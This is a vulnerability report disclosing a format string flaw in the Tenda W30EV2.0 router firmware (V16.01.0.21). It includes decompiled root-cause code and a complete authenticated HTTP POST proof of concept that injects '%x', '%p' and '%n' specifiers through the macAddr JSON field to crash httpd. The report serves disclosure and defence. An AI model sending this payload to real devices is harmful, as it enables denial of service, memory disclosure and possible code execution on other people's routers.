### REPORTING INFO

- Vendor: Tenda
- Product: Tenda W30EV2.0
- Version: V16.01.0.21
- Manufacturer's address: https://www.tendacn.com/
- Firmware download address: https://www.tenda.com.cn/prod/api/data/center/download/541288615886917/778343078879301

### Vulnerability details

Tenda W30EV2.0 V16.01.0.21 was found to contain a format string vulnerability in the `setSwitchImsMode` module handler `formSwitchImsMode` (at `0x952e0`). The `macAddr` array values from the JSON request body are concatenated into a stack buffer `data_buf`, which is then passed directly as the format string argument to `snprintf(_data, 0x400u, data_buf)`. An authenticated attacker can inject format specifiers (e.g., `%x`, `%n`) into the `macAddr` elements to read from or write to arbitrary memory, leading to information disclosure, denial of service (crash), or potentially arbitrary code execution.

#### Root Cause

The `formSwitchImsMode` function (at `0x952e0`) is registered via `moduleRegister("setSwitchImsMode", formSwitchImsMode)` in `ac_register` (at `0x40b88`). It reads the `macAddr` JSON array from the request, then iterates over each array element, appending the raw `child->valuestring` to the stack buffer `data_buf` via:

```c
snprintf(&data_buf[v18], 202 - v18, "%s,", child->valuestring);
```

After the loop completes, the accumulated `data_buf` — which now contains attacker-controlled content — is used directly as the **format string** in a second `snprintf` call:

```c
snprintf(_data, 0x400u, data_buf);
```

No sanitization, escaping, or format-string hardening is applied to `data_buf` before this call. Since `child->valuestring` is fully controlled by the attacker, format specifiers such as `%x`, `%p`, `%s`, and `%n` are interpreted by `snprintf`, resulting in a classic format string vulnerability.

Function `formSwitchImsMode`:
![formSwitchImsMode](image/Pasted%20image%2020260329064351.png)

#### Vulnerable Path

1. The attacker sends a POST request to `/goform/module` with `"setSwitchImsMode"` and a crafted `macAddr` array containing format specifiers.
2. The `formModules` dispatcher (at `0x43988`) routes the request to `formSwitchImsMode` (at `0x952e0`).
3. `formSwitchImsMode` reads the `macAddr` array via `cJSON_GetObjectItem(in, "macAddr")`.
4. It iterates over each child element, calling `snprintf(&data_buf[v18], 202 - v18, "%s,", child->valuestring)` to concatenate the raw user input into `data_buf`.
5. After the loop, it calls `snprintf(_data, 0x400u, data_buf)`, where `data_buf` (containing the injected format specifiers) is interpreted as the format string.
6. The injected `%x` / `%p` specifiers cause `snprintf` to read stack memory; `%n` would write to memory, causing a crash or enabling arbitrary write.

Function registration in `ac_register`:
![ac_register](image/Pasted%20image%2020260329064525.png)

### POC

**Prerequisites:** A valid authenticated session (`sessionid` cookie).

```
POST /goform/module?1774732376454 HTTP/1.1
Host: 127.0.0.1
Content-Length: 91
sec-ch-ua-platform: "Windows"
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36
Accept: text/plain, */*; q=0.01
sec-ch-ua: "Chromium";v="146", "Not-A.Brand";v="24", "Google Chrome";v="146"
Content-Type: application/json
sec-ch-ua-mobile: ?0
Origin: http://127.0.0.1
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://127.0.0.1/index.html?v=0
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Cookie: bLanguage=cn; sessionid=W30EV2.0:0.1.2:ecd9f6
Connection: keep-alive

{"setSwitchImsMode":{
"imsMode":1,"cloudEn":1,"macAddr":["%08x.%08x.%08x","%p.%p.%p.%n"]}}
```

### Result

As shown in the screenshot below, after sending the crafted request containing format specifiers in the `macAddr` array, the httpd process on the QEMU-emulated device immediately crashes with a **Segmentation Fault**

This confirms that:
1. The attacker-controlled `macAddr` values are interpreted as format string specifiers by the vulnerable `snprintf(_data, 0x400u, data_buf)` call.
2. The format specifiers cause the process to access invalid memory addresses on the stack, resulting in an immediate crash.
3. An authenticated attacker can reliably trigger a **denial of service** (httpd process crash) and potentially achieve **information disclosure** (stack memory leak via `%x`/`%p`) or **arbitrary memory write** (via `%n`) depending on the exploit payload.
![result](image/Pasted%20image%2020260329064700.png)